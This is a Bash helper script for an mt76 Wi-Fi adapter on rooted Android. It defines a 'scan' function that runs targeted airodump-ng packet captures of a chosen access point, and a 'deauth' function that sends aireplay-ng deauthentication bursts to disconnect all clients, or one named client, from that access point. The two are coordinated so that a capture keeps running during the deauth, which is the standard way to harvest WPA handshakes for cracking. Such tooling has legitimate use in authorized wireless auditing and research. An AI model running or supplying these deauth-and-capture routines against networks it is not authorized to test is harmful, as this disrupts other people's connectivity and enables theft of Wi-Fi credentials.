# mt76-android scan tools v2: `scan` = table scan; `scan -r` = raw
# airodump; `scan -d <BSSID> [channel]` = targeted capture saved as
# <ESSID>-01.cap in the current directory (channel and ESSID are
# auto-detected when no channel is given); `deauth -d <BSSID>
# [-c <CLIENT>]` = 20-packet deauth burst that never kills a running
# capture of the same target. The whys are in docs/05 (the shared
# header message slot, SIGKILL discipline, alongside semantics).
scan() {
  # A new scan always wins: stop any scan/capture still running in
  # the background first, so two airodumps never fight over mon0.
  sudo pkill -9 -x airodump-ng
  sleep 1
  if [[ "$1" == "-d" ]]; then
    if [[ -z "$2" ]]; then
      echo "usage: scan -d <BSSID> [channel]"
      return 1
    fi
    sudo sh /data/adb/modules/mt76-android/tools/mt76-mon.sh
    local ch="$3"
    local name="capture"
    if [[ -z "$ch" ]]; then
      echo "Detecting channel and ESSID for $2 ..."
      local det=$(sudo sh /data/local/tmp/detect.sh "$2")
      [[ -z "$det" ]] && det=$(sudo sh /data/local/tmp/detect.sh "$2")
      ch="${det%%|*}"
      local essid="${det#*|}"
      if [[ "$det" == *"|"* && -n "$essid" ]]; then
        name="${essid//[^A-Za-z0-9._-]/_}"
        name="${name##.}"
        [[ -z "$name" ]] && name="capture"
      fi
      if [[ -n "$ch" ]]; then
        echo "Channel detected: $ch - locking onto it"
      else
        echo "BSSID not heard - capturing with channel hopping"
      fi
    fi
    echo "Saving capture to: $PWD/$name-01.cap"
    if [[ -n "$ch" ]]; then
      sudo airodump-ng --ignore-negative-one -c "$ch" --bssid "$2" -w "$PWD/$name" --output-format pcap mon0
    else
      sudo airodump-ng --ignore-negative-one --bssid "$2" -w "$PWD/$name" --output-format pcap mon0
    fi
  elif [[ "$1" == "-r" ]]; then
    sudo sh /data/adb/modules/mt76-android/tools/mt76-mon.sh
    sudo airodump-ng mon0
  else
    sudo sh /data/adb/modules/mt76-android/tools/mt76-mon.sh
    sudo "$PREFIX/bin/python3" ~/scanview.py
  fi
}

deauth() {
  if [[ "$1" != "-d" || -z "$2" ]]; then
    echo "usage: deauth -d <BSSID> [-c <CLIENT>]"
    return 1
  fi
  local bssid="$2"
  local client=""
  if [[ "$3" == "-c" && -n "$4" ]]; then
    client="$4"
  fi
  # If a capture is already locked on this same target, deauth
  # alongside it instead of knocking it down.
  local lockline=$(sudo pgrep -a airodump-ng 2>/dev/null | grep -i -- "--bssid $bssid" | head -1)
  local det=""
  if [[ -n "$lockline" ]]; then
    # A capture of this same target is running: NEVER kill it.
    # Locked capture: reuse its channel. Hopping capture: fire
    # alongside as-is - detect.sh must NOT run here, it ends with
    # a global pkill that would kill the capture.
    det=$(echo "$lockline" | grep -oE -- '-c [0-9]+' | head -1 | cut -d' ' -f2)
    if [[ -n "$det" ]]; then
      echo "Capture already locked on channel $det - deauthing alongside it"
    else
      echo "Capture running (channel hopping) - deauthing alongside it"
    fi
  else
    sudo pkill -9 -x airodump-ng
    sudo pkill -9 -x aireplay-ng
    sleep 1
    sudo sh /data/adb/modules/mt76-android/tools/mt76-mon.sh
    echo "Detecting channel for $bssid ..."
    det=$(sudo sh /data/local/tmp/detect.sh "$bssid" | cut -d'|' -f1)
    if [[ -n "$det" ]]; then
      echo "Channel: $det - tuning mon0"
      sudo iw dev mon0 set channel "$det" 2>/dev/null || {
        sudo timeout -s KILL 3 airodump-ng -c "$det" --bssid "$bssid" mon0 </dev/null >/dev/null 2>&1
        sudo pkill -9 -x airodump-ng
      }
    else
      echo "BSSID not heard - deauth may miss if mon0 is on another channel"
    fi
  fi
  if [[ -n "$client" ]]; then
    echo "Deauth: $client from $bssid (20 packets)"
    sudo aireplay-ng --ignore-negative-one --deauth 20 -a "$bssid" -c "$client" mon0
  else
    echo "Deauth: all clients of $bssid (20 packets)"
    sudo aireplay-ng --ignore-negative-one --deauth 20 -a "$bssid" mon0
  fi
}
